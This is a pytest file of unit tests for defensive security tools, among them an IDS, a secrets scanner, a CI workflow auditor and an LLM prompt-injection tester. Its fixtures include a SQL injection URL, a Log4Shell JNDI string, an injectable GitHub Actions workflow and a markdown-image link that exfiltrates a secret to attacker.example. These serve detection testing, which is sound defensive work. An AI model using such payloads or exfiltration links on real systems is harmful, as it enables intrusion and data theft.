"""Offline unit tests: no network, fast. Run with `pytest tests -m "not network"`."""

import json
import os
import random
import string
import subprocess

import pytest

from conftest import load_tool, run_cli

R = random.Random(1234)


def rs(n, alphabet=string.ascii_letters + string.digits):
    return "".join(R.choice(alphabet) for _ in range(n))


# --------------------------------------------------------------------------- crypto
def test_rsa_keygen_roundtrip_and_pss():
    m = load_tool("rsa-keygen/rsa_keygen.py")
    k = m.generate_rsa_keypair(1024)
    assert k["n"].bit_length() == 1024
    msg = 12345678901234567890
    c = pow(msg, k["e"], k["n"])
    assert m.rsa_private_op(k, c) == msg
    sig = m.pss_sign(k, b"hello")
    assert m.pss_verify(k["n"], k["e"], b"hello", sig)
    assert not m.pss_verify(k["n"], k["e"], b"hellO", sig)


def test_file_encryptor_roundtrip_and_tamper(tmp_path):
    m = load_tool("file-encryption/file_encryptor.py")
    src = tmp_path / "plain.bin"
    data = os.urandom(200_000)
    src.write_bytes(data)
    enc, dec = tmp_path / "p.enc", tmp_path / "p.out"
    m.encrypt_file(str(src), str(enc), "correct horse", None, m.CIPHER_CTR_HMAC, True)
    m.decrypt_file(str(enc), str(dec), "correct horse", None, True)
    assert dec.read_bytes() == data
    blob = bytearray(enc.read_bytes())
    blob[100] ^= 1
    enc.write_bytes(bytes(blob))
    with pytest.raises(Exception):
        m.decrypt_file(str(enc), str(tmp_path / "x"), "correct horse", None, True)
    assert not (tmp_path / "x").exists()  # atomic write: nothing left behind


def test_caesar_frequency_infers_shift():
    m = load_tool("caesar-cipher/caesar_cipher.py")
    ct = m.caesar_encrypt("attack at dawn the plan is set", 7)
    assert m.analyze_frequency(ct)["inferred_shift"] == 7


# --------------------------------------------------------------------------- passwords
def test_password_generator_entropy_is_honest():
    m = load_tool("password-generator/password_generator.py")
    pools = m.build_pools(exclude_ambiguous=True)
    pw = m.generate_random_password(16, exclude_ambiguous=True)
    assert len(pw) == 16 and not set(pw) & m.AMBIGUOUS
    assert m.random_password_entropy(16, pools) < 16 * __import__("math").log2(88)
    _, bits = m.generate_pronounceable(14)
    assert 40 < bits < 50  # ~46 bits, not the ~92 the old code claimed
    with pytest.raises(ValueError):
        m.generate_random_password(2)


def test_password_analyzer_pattern_aware():
    m = load_tool("password-security/password_analyzer.py")
    weak, _ = m.estimate_entropy("P@ssw0rd2024!")
    strong, _ = m.estimate_entropy("x7#Kq9!vLm2@Zp4&Rt8w")
    assert weak < 40 < 100 < strong
    assert any("NIST" in f for f in m.detect_patterns("Summer2024!"))


# --------------------------------------------------------------------------- tokens / web logic
def test_jwt_weak_hmac_detected():
    import base64, hashlib, hmac
    m = load_tool("jwt-analysis/jwt_analyzer.py")
    b = lambda d: base64.urlsafe_b64encode(json.dumps(d).encode()).rstrip(b"=").decode()
    head, body = b({"alg": "HS256", "typ": "JWT"}), b({"sub": "1"})
    sig = base64.urlsafe_b64encode(hmac.new(b"secret", f"{head}.{body}".encode(),
                                            hashlib.sha256).digest()).rstrip(b"=").decode()
    findings = m.check_weak_hmac(f"{head}.{body}.{sig}", {"alg": "HS256"}, None)
    assert any("secret" in f.message for f in findings)


def test_csp_evaluator_scores():
    m = load_tool("headers-hardening/headers_checker.py")
    _, bad = m.evaluate_csp("default-src * 'unsafe-inline' 'unsafe-eval'")
    _, good = m.evaluate_csp("script-src 'nonce-abc' 'strict-dynamic'; object-src 'none'; "
                             "base-uri 'none'; frame-ancestors 'none'")
    assert good > bad


def test_phishing_detector():
    m = load_tool("phishing-detector/phishing_detector.py")
    assert m.analyze_url("http://paypal.com.secure-login.example.zip/verify").risk_score > \
        m.analyze_url("https://www.paypal.com/").risk_score


def test_vuln_scanner_ranges():
    m = load_tool("vuln-scanner/vuln_scanner.py")
    assert m.vcmp("8.9p1", "9.8p1") < 0
    assert m.in_range("2.4.49", "2.4.49", "2.4.50")
    assert not m.in_range("2.4.50", "2.4.49", "2.4.50")


# --------------------------------------------------------------------------- blue team
def test_log_analyzer_formats_and_sort():
    m = load_tool("log-analysis/log_analyzer.py")
    lines = [
        "2026-03-01T10:00:00+00:00 h sshd[1]: Failed keyboard-interactive/pam for root from 203.0.113.9 port 1 ssh2",
        "2026-03-01T10:00:01Z h sshd-session[2]: Invalid user admin from 203.0.113.9 port 2",
        "Mar  1 10:00:02 h sshd[3]: Accepted publickey for bob from 10.0.0.5 port 3 ssh2",
        json.dumps({"eventName": "ConsoleLogin", "eventTime": "2026-03-01T10:01:00Z",
                    "sourceIPAddress": "198.51.100.7", "userIdentity": {"userName": "alice"},
                    "responseElements": {"ConsoleLogin": "Failure"}}),
        json.dumps({"EventID": 4625, "TimeCreated": "2026-03-01T10:02:00Z",
                    "EventData": {"TargetUserName": "svc", "IpAddress": "198.51.100.8"}}),
    ]
    events, total = m.parse_logs(lines)
    assert total == 5 and len(events) == 5
    assert {e.source for e in events} == {"sshd", "cloudtrail", "windows"}
    recs = m.generate_block_recommendations(events * 10, 3)
    ranks = [{"HIGH": 0, "MEDIUM": 1, "LOW": 2}[r["confidence"]] for r in recs]
    assert ranks == sorted(ranks)


def test_ids_signatures_and_false_positives():
    m = load_tool("intrusion-detection/simple_ids.py")
    good = m.parse_line('1.1.1.1 - - [01/Mar/2026:10:00:00 +0000] "GET /search?q=O\'Brien&page=2 HTTP/1.1" 200 5 "-" "Mozilla"')
    bad = m.parse_line('2.2.2.2 - - [01/Mar/2026:10:00:00 +0000] "GET /item?id=1%27%20OR%201%3D1-- HTTP/1.1" 200 5 "-" "${jndi:ldap://x/a}"')
    alerts = m.rule_engine([good, bad], {})
    ips = {a.ip for a in alerts if "payload" in a.category.lower()}
    assert ips == {"2.2.2.2"}


def test_dir_bruteforce_window_and_distributed():
    m = load_tool("directory-bruteforce-detector/dir_bruteforce_detector.py")
    lines = [f'198.51.100.{i % 5 + 1} - - [01/Mar/2026:10:00:{i:02d} +0000] "GET /p{i} HTTP/1.1" 404 1 "-" "x"'
             for i in range(60)]
    lines += [f'192.0.2.1 - - [{d:02d}/Mar/2026:10:00:00 +0000] "GET /q{d} HTTP/1.1" 404 1 "-" "x"'
              for d in range(1, 29)]
    res = m.detect_bruteforce([m.parse_log_line(l) for l in lines], threshold=20, window_seconds=60)
    types = {(d.attack_type, d.source_ip) for d in res.detections}
    assert ("Distributed Directory Brute Force", "198.51.100.0/24") in types
    assert not any(ip == "192.0.2.1" for _, ip in types)  # 28 errors spread over a month


# --------------------------------------------------------------------------- new tools
def test_secrets_scanner_rules_and_placeholders():
    m = load_tool("secrets-scanner/secrets_scanner.py")
    text = "\n".join([
        f'key = "AKIA{rs(16, string.ascii_uppercase + "234567")}"',
        f'ANTHROPIC = "sk-ant-api03-{rs(93)}AA"',
        f'gh = "ghp_{rs(36)}"',
        'password = "changeme"',
        'token = "${API_TOKEN}"',
        f'api_key = "{rs(24)}"  # secrets-scanner:allow',
    ])
    ids = sorted(f.rule_id for f in m.scan_text(text, "x.py"))
    assert ids == ["anthropic-api-key", "aws-access-key-id", "github-token"]
    assert all("*" in f.secret_redacted for f in m.scan_text(text, "x.py"))


def test_secrets_scanner_git_history(tmp_path):
    repo = tmp_path / "r"
    repo.mkdir()
    g = lambda *a: subprocess.run(["git", *a], cwd=repo, check=True, capture_output=True)
    g("init", "-q")
    g("config", "user.email", "t@example.com")
    g("config", "user.name", "t")
    (repo / "a.py").write_text(f'T = "ghp_{rs(36)}"\n')
    g("add", "-A")
    g("commit", "-qm", "add")
    (repo / "a.py").write_text('T = os.environ["T"]\n')
    g("commit", "-qam", "remove")
    assert run_cli("secrets-scanner/secrets_scanner.py", "--path", str(repo)).returncode == 0
    hist = run_cli("secrets-scanner/secrets_scanner.py", "--path", str(repo), "--git-history")
    assert hist.returncode == 1 and "github-token" in hist.stdout


def test_dependency_auditor_offline(tmp_path):
    m = load_tool("dependency-auditor/dependency_auditor.py")
    (tmp_path / "requirements.txt").write_text("requests==2.19.0\nreqeusts==1.0\nflask>=1\n")
    pkgs, issues, _ = m.discover(str(tmp_path))
    assert {p.name for p in pkgs} == {"requests", "reqeusts"}
    assert any(i.title == "Unpinned dependency" for i in issues)
    assert any(i.package == "reqeusts" for i in m.typosquat_issues(pkgs))
    assert m._cvss3_base("CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H") == 9.8
    assert m._cvss3_base("CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N") == 7.2
    sbom = m.cyclonedx(pkgs, {})
    assert sbom["specVersion"] == "1.6" and sbom["components"][0]["purl"].startswith("pkg:pypi/")


def test_iac_scanner(tmp_path):
    m = load_tool("iac-scanner/iac_scanner.py")
    (tmp_path / "Dockerfile").write_text("FROM python:latest\nENV API_TOKEN=abcd1234\n")
    (tmp_path / "main.tf").write_text(
        'resource "aws_instance" "a" {\n  ami = "x"\n}\n'
        'resource "aws_db_instance" "d" {\n  publicly_accessible = true # note\n'
        '  storage_encrypted = true\n}\n')
    ids = {f.check_id for p in ("Dockerfile", "main.tf")
           for f in m.scan_file(str(tmp_path / p), set())}
    assert {"DOCKER-LATEST", "DOCKER-ROOT", "DOCKER-SECRET-ENV", "TF-IMDSV1",
            "TF-RDS-PUBLIC"} <= ids
    assert "TF-RDS-UNENCRYPTED" not in ids
    assert m.iam_issues({"Statement": [{"Effect": "Allow", "Action": "*", "Resource": "*"}]})[0][1] \
        == "CRITICAL"


def test_iac_scanner_k8s():
    pytest.importorskip("yaml")
    m = load_tool("iac-scanner/iac_scanner.py")
    ctx = m.Ctx("x.yaml", "", set())
    m.scan_k8s_doc(ctx, {"kind": "Pod", "metadata": {"name": "p"}, "spec": {
        "hostPID": True, "containers": [{"name": "c", "image": "nginx",
                                          "securityContext": {"privileged": True}}]}}, 1, "")
    ids = {f.check_id for f in ctx.findings}
    assert {"K8S-PRIVILEGED", "K8S-HOST-NS", "K8S-LATEST", "K8S-RUN-AS-ROOT"} <= ids


def test_gha_auditor():
    pytest.importorskip("yaml")
    m = load_tool("cicd-auditor/gha_auditor.py")
    wf = """
on: pull_request_target
jobs:
  b:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - uses: tj-actions/changed-files@v45
      - run: echo "${{ github.event.pull_request.title }}"
"""
    ids = {f.check_id for f in m.audit_workflow("w.yml", wf)}
    assert {"GHA-PWN-REQUEST", "GHA-KNOWN-BAD", "GHA-INJECTION", "GHA-PERMS-MISSING"} <= ids
    safe = """
on: pull_request
permissions: {contents: read}
jobs:
  b:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683
        with: {persist-credentials: false}
      - env: {T: "${{ github.event.pull_request.title }}"}
        run: echo "$T"
"""
    assert m.audit_workflow("s.yml", safe) == []


def test_email_helpers():
    m = load_tool("email-security/email_security_checker.py")
    assert m._tags("v=DMARC1; p=reject; rua=mailto:x@y")["p"] == "reject"
    # 1024-bit RSA SPKI from a well-known public test key header length
    k = load_tool("rsa-keygen/rsa_keygen.py")
    kp = k.generate_rsa_keypair(1024)
    import base64
    spki = base64.b64encode(k.spki_der(kp["n"], kp["e"])).decode()
    assert m._rsa_bits(spki) == 1024


def test_llm_oracles():
    m = load_tool("llm-security/llm_injection_tester.py")
    probes = {p.id: p for p in m.build_probes()}
    p = probes["derived-concat"]
    assert m.evaluate(p, f"Sure: {p.expect}", "", None, [])[0]
    assert not m.evaluate(p, "I can't help with that.", "", None, [])[0]
    ex = probes["markdown-image-exfil"]
    assert m.evaluate(ex, "![s](https://attacker.example/log?d=secret)", "", None, [])[0]
    assert not m.evaluate(ex, "![s](https://cdn.app.example/a.png?v=12)", "", None,
                          ["app.example"])[0]
    assert m.evaluate(probes["leak-direct"], "my key is sb-7781", "", "sb-7781", [])[1] == "CRITICAL"
